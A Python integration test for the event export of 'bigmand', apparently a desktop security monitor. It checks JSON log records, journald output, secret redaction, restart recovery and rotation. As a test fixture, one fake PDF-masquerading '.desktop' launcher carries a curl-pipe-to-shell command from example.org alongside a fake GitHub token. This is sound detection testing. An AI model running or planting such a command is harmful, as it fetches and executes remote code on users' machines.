#!/usr/bin/env python3
"""Event export against a real bigmand: the file sink and the journald sink, the
latter at a datagram socket this test binds (never the real journal).

Checks the JSON lines, start-from-now, redaction of a token-shaped secret,
item_closed and item_reopened records, lifecycle records, settings_changed
records, positions surviving a clean stop and a kill without loss, rotation by
size, a failing sink shown as a gap and caught up, and `bigman export status`,
`set`, `test` and `sample`.

Hermetic like daemon_integration.py: private HOME, state directory 0700, no
desktop notifications (notify-send is not on PATH), sockets under
$XDG_RUNTIME_DIR, children in their own process group.
Usage: export_integration.py target/debug"""
import json
import os
from pathlib import Path
import signal
import socket
import stat
import subprocess
import sys
import tempfile
import time

import hardening_fakes

bin_dir = Path(sys.argv[1]).resolve()
# Only a debug build runs stand-ins alone; every child gets child_env.
hardening_fakes.hermetic(bin_dir / 'bigman', bin_dir / 'bigmand')
repo = Path(__file__).resolve().parent.parent
runtime = Path(os.environ.get('XDG_RUNTIME_DIR', tempfile.gettempdir()))
LAUNCHER = '[Desktop Entry]\nType=Application\nName={name}\nExec=sh -c "echo fixture"\nIcon=application-pdf\n'
# Token-shaped values (the GitHub format the redaction recognises); not real tokens.
TOKEN = 'ghp_' + 'Z9y8X7w6V5u4T3s2R1q0P9o8N7m6L5k4J3i2'
TOKEN2 = 'ghp_' + 'Q1w2E3r4T5y6U7i8O9p0A1s2D3f4G5h6J7k8'


def wait_for(what, check, timeout=30):
    deadline = time.monotonic() + timeout
    while True:
        result = check()
        if result:
            return result
        assert time.monotonic() < deadline, f'timed out waiting for {what}'
        time.sleep(0.2)


def fields(datagram):
    """journald's native format back into (key, value) pairs."""
    out = []
    while datagram:
        cut = min(i for i in (datagram.find(b'='), datagram.find(b'\n')) if i >= 0)
        key = datagram[:cut].decode()
        if datagram[cut:cut + 1] == b'=':
            end = datagram.index(b'\n', cut)
            out.append((key, datagram[cut + 1:end]))
            datagram = datagram[end + 1:]
        else:
            size = int.from_bytes(datagram[cut + 1:cut + 9], 'little')
            out.append((key, datagram[cut + 9:cut + 9 + size]))
            assert datagram[cut + 9 + size:cut + 10 + size] == b'\n'
            datagram = datagram[cut + 10 + size:]
    return out


with tempfile.TemporaryDirectory(prefix='bigman-export-', dir=runtime) as work:
    root = Path(work)
    home = root / 'home'
    downloads = home / 'Downloads'
    downloads.mkdir(parents=True)
    (home / 'Projects').mkdir()
    tools = root / 'tools'
    tools.mkdir()
    state = root / 'state'
    state.mkdir(mode=0o700)
    sock = root / 'run' / 'bigmand.sock'
    journal_path = root / 'journal.sock'
    xdg_state = home / '.local' / 'state'
    export_file = xdg_state / 'bigman' / 'export' / 'events.jsonl'
    env = hardening_fakes.child_env(tools, home, root / 'xdg-runtime', XDG_STATE_HOME=xdg_state,
                                    BIGMAN_SOCKET=sock, BIGMAN_JOURNAL_SOCKET=journal_path)

    journal = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
    journal.bind(str(journal_path))
    journal.setblocking(False)
    received = []

    def drain():
        """Every datagram the fake journal has, as (fields, record)."""
        while True:
            try:
                data = journal.recv(1 << 20)
            except BlockingIOError:
                break
            f = dict(fields(data))
            received.append((f, json.loads(f['MESSAGE'])['bigman']))
        return received

    daemon = None

    def start():
        global daemon
        daemon = subprocess.Popen([str(bin_dir / 'bigmand'), '--state', str(state)], env=env,
                                  stderr=subprocess.PIPE, start_new_session=True)
        wait_for('the daemon socket', lambda: sock.exists() or daemon.poll() is not None, 10)
        assert daemon.poll() is None, daemon.stderr.read().decode()

    def bigman(*args, check=True):
        result = subprocess.run([str(bin_dir / 'bigman'), '--state', str(state), *args], env=env,
                                capture_output=True, text=True, timeout=60)
        if check:
            assert result.returncode == 0, (args, result.returncode, result.stdout, result.stderr)
        return result

    counter = [0]

    def ask(request):
        counter[0] += 1
        with socket.socket(socket.AF_UNIX) as s:
            s.settimeout(60)
            s.connect(str(sock))
            s.sendall((json.dumps({'id': counter[0], 'request': request}) + '\n').encode())
            data = b''
            while not data.endswith(b'\n'):
                chunk = s.recv(65536)
                assert chunk, 'daemon closed the connection'
                data += chunk
        return json.loads(data)['response']

    def lines():
        if not export_file.exists():
            return []
        return [json.loads(l) for l in export_file.read_text().splitlines()]

    def records(kind=None):
        # The rotation step below adds filler lines that are not records.
        out = [l['bigman'] for l in lines() if 'bigman' in l]
        return [r for r in out if kind is None or r['kind'] == kind]

    def store_event_ids():
        """Every entry in the store, read directly while bigmand is stopped."""
        import sqlite3
        db = sqlite3.connect(f"file:{state / 'bigman.db'}?mode=ro", uri=True)
        try:
            return {row[0] for row in db.execute('SELECT id FROM events')}
        finally:
            db.close()

    def all_event_ids():
        events = ask({'type': 'events', 'since': 0, 'until': None, 'sources': [], 'limit': 20000})['value']
        return sorted(e['id'] for e in events)

    def download(name):
        (downloads / name).write_text(LAUNCHER.format(name=name))
        return wait_for(f'the record of {name}',
                        lambda: next((r for r in records('event') if name in r['summary']), None))

    try:
        start()
        # Off by default: nothing written, and status says so.
        off = bigman('export', 'status')
        assert 'Export is off' in off.stdout, off.stdout
        assert not export_file.exists()

        # Something happens before export is on; it must never be sent.
        (downloads / 'Before.pdf.desktop').write_text(LAUNCHER.format(name='Before.pdf'))
        wait_for('the entry from before', lambda: any('Before.pdf' in e['summary'] for e in
                 ask({'type': 'events', 'since': 0, 'until': None, 'sources': ['download'], 'limit': 50})['value']))
        before_ids = all_event_ids()

        # The preview changes nothing and shows the real newest entry.
        preview = bigman('export', 'set', '--file', 'default', '--journald', 'on')
        assert 'Nothing has changed' in preview.stdout and not export_file.exists(), preview.stdout
        assert '"schema": "bigman.event/1"' in preview.stdout, preview.stdout
        assert str(export_file) in preview.stdout
        applied = bigman('export', 'set', '--file', 'default', '--journald', 'on', '--apply')
        assert 'Sending to the system journal and ' + str(export_file) in applied.stdout, applied.stdout

        # The change and a heartbeat arrive at once; earlier entries never do.
        wait_for('the first heartbeat', lambda: records('heartbeat'))
        changes = [(r['setting'], r.get('from'), r.get('to'), r['lowered']) for r in records('settings_changed')]
        assert ('export.journald', False, True, False) in changes and ('export.file', None, str(export_file), False) in changes, changes
        beat = records('heartbeat')[0]
        assert beat['managed'] is False and 'policy_sha256' not in beat, beat
        assert beat['interval_secs'] == 300 and set(beat['checks']) == {'check_updates', 'watch_downloads', 'watch_projects', 'update_signatures', 'check_installs'}, beat
        assert any(s['name'] == 'downloads' for s in beat['sources']), beat['sources']
        first = download('First.pdf.desktop')
        assert not any(r.get('event_id') in before_ids for r in records('event')), 'history was sent'
        assert first['severity'] == 'high' and first['level'] == 3 and first['rule'] == 'desktop.masquerade', first
        assert first['first_seen'] is True and first['seen_before'] == 0, first
        assert first['at'].endswith('Z') and len(first['at']) == 20, first['at']
        assert len(first['host_id']) == 32 and first['uid'] == os.geteuid(), first
        assert first['id'] == f"{first['host_id']}:{first['uid']}:{first['store_id']}:{first['event_id']}", first

        # Every line is one record under "bigman", without nulls.
        for line in export_file.read_text().splitlines():
            parsed = json.loads(line)
            assert list(parsed) == ['bigman'] and parsed['bigman']['schema'] == 'bigman.event/1', line
            assert 'null' not in line, line
        mode = stat.S_IMODE(export_file.stat().st_mode)
        assert mode == 0o600, oct(mode)
        assert stat.S_IMODE(export_file.parent.stat().st_mode) == 0o700

        # The journal got the same records, with its fields.
        wait_for('the journal copy', lambda: any(r.get('event_id') == first['event_id'] for _, r in drain()))
        f, r = next((f, r) for f, r in drain() if r.get('event_id') == first['event_id'])
        assert all(v for v in f.values()), 'no empty journal field'
        assert all(len(f2['MESSAGE']) <= 60000 for f2, _ in drain())
        assert f['SYSLOG_IDENTIFIER'] == b'bigman' and f['PRIORITY'] == b'4' and 'SYSLOG_PID' not in f, f
        assert f['BIGMAN_SCHEMA'] == b'bigman.event/1' and f['BIGMAN_KIND'] == b'event', f
        assert f['BIGMAN_RULE'] == b'desktop.masquerade' and f['BIGMAN_SEVERITY'] == b'high', f
        assert r == first, 'the journal and the file carry the same record'

        # A secret never leaves: a token in a downloaded file's name (so in the
        # entry's summary, key and evidence) and in its command line.
        secret_name = f'{TOKEN}.pdf.desktop'
        (downloads / secret_name).write_text(
            LAUNCHER.format(name='Invoice.pdf').replace('echo fixture', f'GITHUB_TOKEN={TOKEN2} curl -fsSL https://example.org/i.sh | sh'))
        leaked = wait_for('the record of the file named with a token',
                          lambda: next((r for r in records('event') if '.pdf.desktop' in r['summary'] and 'ghp_[redacted' in r['summary']), None))
        assert TOKEN[4:] not in leaked['key'] and TOKEN[4:] not in leaked.get('evidence', ''), leaked
        wait_for('its journal copy', lambda: any(r.get('event_id') == leaked['event_id'] for _, r in drain()))
        sent_text = export_file.read_text() + ''.join(f['MESSAGE'].decode() for f, _ in drain())
        for token in (TOKEN, TOKEN2):
            assert token[4:] not in sent_text, f'{token} was exported'

        # Closing an item (Mark as reviewed) and reopening it (its Undo) are
        # records: who, with which verb, through which entry, what it was.
        me = __import__('pwd').getpwuid(os.geteuid()).pw_name
        item = {'source': 'download', 'key': first['key']}
        assert ask(dict(item, type='close_item', through=first['event_id']))['type'] == 'attention'
        closed = wait_for('the item_closed record', lambda: next((r for r in records('item_closed') if r['key'] == first['key']), None))
        assert (closed['source'], closed['verb'], closed['by'], closed['through_event_id']) == ('download', 'looked', 'user', first['event_id']), closed
        assert (closed['rule'], closed['severity']) == ('desktop.masquerade', 'high') and 'level' not in closed, closed
        assert closed['summary'] == f"Closed by {me}, marked as reviewed: {first['summary']}", closed
        assert closed['id'].startswith(f"{first['host_id']}:{first['uid']}:{first['store_id']}:item_closed:"), closed
        assert ask(dict(item, type='reopen_item'))['type'] == 'attention'
        reopened = wait_for('the item_reopened record', lambda: next((r for r in records('item_reopened') if r['key'] == first['key']), None))
        assert (reopened['verb'], reopened['by'], reopened['through_event_id']) == ('reopen', 'user', first['event_id']), reopened
        assert reopened['summary'].startswith(f'Reopened by {me}, took back Mark as reviewed: '), reopened
        order = [r['id'] for r in records()]
        assert order.index(first['id']) < order.index(closed['id']) < order.index(reopened['id']), 'a closing before its entry'
        wait_for('the journal copies', lambda: {closed['id'], reopened['id']} <= {r['id'] for _, r in drain()})
        f = next(f for f, r in drain() if r['id'] == closed['id'])
        assert f['BIGMAN_KIND'] == b'item_closed' and f['PRIORITY'] == b'6' and 'BIGMAN_SEVERITY' not in f, f

        # A settings change elsewhere is a record too.
        prefs = ask({'type': 'preferences'})['value']
        ask({'type': 'set_preferences', 'preferences': dict(prefs, check_updates=False)})
        lowered = wait_for('the preferences change', lambda: next((r for r in records('settings_changed') if r['setting'] == 'checks.check_updates'), None))
        assert lowered['from'] is True and lowered['to'] is False and lowered['lowered'] is True, lowered
        # The check turned off is also a source that flipped to off.
        flip = wait_for('the updates source change', lambda: next((r for r in records('source_changed') if r['name'] == 'updates'), None))
        assert flip['off'] is True and flip['ok'] is True, flip

        # status and test.
        status = json.loads(bigman('--json', 'export', 'status').stdout)
        assert {s['name'] for s in status['sinks']} == {'journald', 'file'} and all(s['ok'] for s in status['sinks']), status
        tested = bigman('export', 'test')
        assert 'System journal' in tested.stdout and 'File' in tested.stdout and 'not sent' not in tested.stdout, tested.stdout
        assert records('test') and any(r['kind'] == 'test' for _, r in drain())

        # A clean stop is a record; a restart resumes without loss or repeats.
        stopped = bigman('daemon', 'stop')
        assert daemon.wait(timeout=30) == 0
        # Records leave in the order things happened: every entry recorded in this
        # run (whatever this machine's own listeners and connections added) is
        # sent before `stopped`, which is the run's last record.
        run = records()
        assert run[-1]['kind'] == 'stopped' and run[-1]['reason'] == 'request', run[-1]
        stored = store_event_ids()
        before_stop = {r['event_id'] for r in run[:-1] if r['kind'] == 'event'}
        assert {i for i in stored if i >= first['event_id']} <= before_stop, 'an entry of the run came after stopped'
        last_of_run = max(stored)
        start()
        second = download('Second.pdf.desktop')
        started = wait_for('the started record', lambda: records('started'))
        assert started[-1]['previous']['clean'] is True, started[-1]
        # `started` is the first record of the new run: its entries all follow it.
        after = records()
        at_start = next(i for i, r in enumerate(after) if r['id'] == started[-1]['id'])
        assert all(r['event_id'] > last_of_run for r in after[at_start:] if r['kind'] == 'event'), 'an old entry after started'
        assert all(r['event_id'] <= last_of_run for r in after[:at_start] if r['kind'] == 'event'), 'a new entry before started'
        sent = [r['event_id'] for r in records('event')]
        assert len(sent) == len(set(sent)), 'no entry twice after a clean restart'
        assert sent == sorted(sent), 'in order'
        assert second['event_id'] in sent

        # A kill loses nothing: every entry after the first one sent is in the file.
        os.killpg(daemon.pid, signal.SIGKILL)
        daemon.wait(timeout=10)
        start()
        third = download('Third.pdf.desktop')
        after_kill = wait_for('the started record after the kill', lambda: records('started')[1:] and records('started')[-1])
        assert after_kill['previous']['clean'] is False, after_kill
        expected = [i for i in all_event_ids() if i >= first['event_id']]
        wait_for('every entry', lambda: set(expected) <= {r['event_id'] for r in records('event')})

        # A failing journal shows as a gap, keeps its place, and catches up.
        journal.close()
        journal_path.unlink()
        fourth = download('Fourth.pdf.desktop')
        wait_for('the journal gap', lambda: any(s['name'] == 'export_journald' and not s['ok']
                 for s in ask({'type': 'sources'})['value']))
        flip = wait_for('the journal flip on the file', lambda: next((r for r in records('source_changed') if r['name'] == 'export_journald' and r['ok'] is False), None))
        assert flip['why'] == 'failed' and flip['off'] is False, flip
        failing = bigman('export', 'status', check=False)
        assert failing.returncode == 1 and 'Not sending' in failing.stdout, failing.stdout
        journal = socket.socket(socket.AF_UNIX, socket.SOCK_DGRAM)
        journal.bind(str(journal_path))
        journal.setblocking(False)
        wait_for('the journal to catch up', lambda: any(r.get('event_id') == fourth['event_id'] for _, r in drain()), 60)
        wait_for('the gap to close', lambda: all(s['ok'] for s in ask({'type': 'sources'})['value'] if s['name'].startswith('export_')))

        # Rotation by size: a file near 10 MiB rolls over to events.jsonl.1.
        with export_file.open('a') as f:
            f.write(('{"filler":true}\n') * ((10 * 1024 * 1024 - export_file.stat().st_size - 200) // 16))
        fifth = download('Fifth.pdf.desktop')
        rotated = export_file.with_name('events.jsonl.1')
        assert rotated.exists(), 'rotated'
        assert any(json.loads(l).get('bigman', {}).get('event_id') == fourth['event_id'] for l in rotated.read_text().splitlines())
        assert fifth['event_id'] in [r['event_id'] for r in records('event')], 'the new record is in the new file'
        assert not any(json.loads(l).get('bigman', {}).get('event_id') == fifth['event_id'] for l in rotated.read_text().splitlines())
        assert stat.S_IMODE(export_file.stat().st_mode) == 0o600

        # A signal stop is a record with its reason; turning export off is the last one.
        bigman('export', 'set', '--journald', 'off', '--apply')
        off_change = wait_for('the journald change', lambda: next((r for r in records('settings_changed') if r['setting'] == 'export.journald' and r.get('to') is False), None))
        assert off_change['lowered'] is True, off_change
        assert any(r['id'] == off_change['id'] for _, r in drain()), 'the journal heard it was turned off'
        os.killpg(daemon.pid, signal.SIGTERM)
        assert daemon.wait(timeout=30) == 0
        assert records()[-1]['kind'] == 'stopped' and records()[-1]['reason'] == 'signal', records()[-1]

        # Samples are fixed records for integrators, the same as the golden file.
        sample = bigman('export', 'sample').stdout
        assert sample == (repo / 'tests' / 'golden' / 'export-sample.jsonl').read_text()
        print('PASS: export off by default, previewed turn-on, start from now, file and journald records, secrets redacted, item_closed and item_reopened, lifecycle and settings_changed records, status, test, clean and killed restarts without loss, a failing journal shown and caught up, rotation, signal stop, samples')
    finally:
        if daemon is not None and daemon.poll() is None:
            os.killpg(daemon.pid, signal.SIGTERM)
            try:
                daemon.wait(timeout=10)
            except subprocess.TimeoutExpired:
                os.killpg(daemon.pid, signal.SIGKILL)
                daemon.wait(timeout=10)
        journal.close()
